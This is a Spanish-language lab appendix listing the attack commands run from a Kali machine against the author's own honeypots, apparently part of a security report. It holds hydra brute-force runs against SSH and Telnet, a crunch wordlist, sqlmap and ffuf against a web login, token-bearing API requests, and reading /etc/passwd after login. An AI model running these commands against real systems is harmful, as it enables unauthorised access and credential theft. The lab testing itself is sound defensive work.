# Comandos de ataque usados desde Kali (192.168.10.30)

> Solo contra los señuelos propios del laboratorio. Los marcados con ✅ aparecen tal cual en las
> capturas del informe; los marcados con ➕ son comandos de referencia equivalentes (la captura
> no muestra la línea completa) y deben ajustarse a lo que ejecutaron.

## Caso 1 - SSH (Cowrie)
```bash
crunch 7 7 -t toor%%% -o dict.txt                  # ✅ 1000 contraseñas (toor000..toor999)
hydra -l root -P dict.txt ssh://192.168.10.10      # ✅ encuentra root / toor123 en ~8 s
ssh root@192.168.10.10                              # ✅ luego: whoami, pwd, ls, cat /etc/passwd
```

## Caso 2 - Login web
```bash
sqlmap -u http://192.168.10.10/login --data "user=admin&pass=admin" --batch   # ➕ ver Fig. 5.22-5.23
ffuf -u http://192.168.10.10/FUZZ -w <lista_de_directorios>                  # ➕ ver Fig. 5.24-5.25
```

## Caso 3 - API honeytoken
```bash
curl -H "Authorization: Bearer 123456789"   http://192.168.10.10:8080/api/v1/users           # clave genérica -> 100300
curl -H "Authorization: Bearer Token4p1**"  http://192.168.10.10:8080/api/v1/datos_privados  # honeytoken     -> 100301
```

## Caso 4 - SpamTrap SMTP
```bash
swaks --server 192.168.10.10:2525 --from test@externo.com --to admin@acme-corp.local --header "Subject: prueba"   # ➕
# (con nc el DATA falla: nc envía LF y SMTP exige CRLF)
```

## Caso 5 - IoT Telnet
```bash
nmap -sV -p 22,23,80 192.168.10.10                         # ✅ puerto 23 -> "Cowrie Honeypot telnetd"
hydra -C iot_creds.txt telnet://192.168.10.10              # ➕ 4 credenciales válidas en < 25 s
telnet 192.168.10.10                                        # ✅ admin/admin; whoami, uname -a, cat /proc/cpuinfo, wget..., chmod +x ...
```
